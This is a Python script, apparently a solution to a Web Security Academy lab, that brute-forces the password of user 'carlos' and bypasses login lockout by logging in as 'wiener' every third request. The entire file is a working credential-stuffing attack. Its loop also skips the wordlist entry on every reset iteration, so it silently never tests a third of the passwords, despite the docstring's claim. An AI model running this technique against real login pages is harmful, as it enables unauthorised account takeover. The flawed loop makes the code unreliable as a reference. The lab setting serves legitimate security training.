"""
Task: Brute force the password for the user "carlos" while bypassing login rate limiting.

Description:
    The script attempts passwords for the user "carlos" from a wordlist. Since the application blocks login attempts after three failed tries,
    the script sends a successful login request using known valid credentials (wiener:peter) every third attempt to reset the failure
    counter. This allows continuous brute forcing until the correct password for "carlos" is found.
"""

import requests, sys

session = requests.session()
url = 'https://0a9700a703bce33f84c637c400d700d4.web-security-academy.net/login'

def password_bruteforce(username):
    i=1
    with open('./credentials/passwords.txt') as f:
        for line in f:
            password = line.strip()
            if i%3==0:
                payload = {
                    'username': 'wiener',
                    'password': 'peter'
                }
                r = session.post(url, data=payload)
            else:
                payload = {
                    'username': username,
                    'password': password
                }
                response = session.post(url, data=payload)
                if 'Incorrect password' not in response.text:
                    print(f"[*] Valid credentials, {username}:{password}")
                    sys.exit(0)
            i+=1

password_bruteforce('carlos')
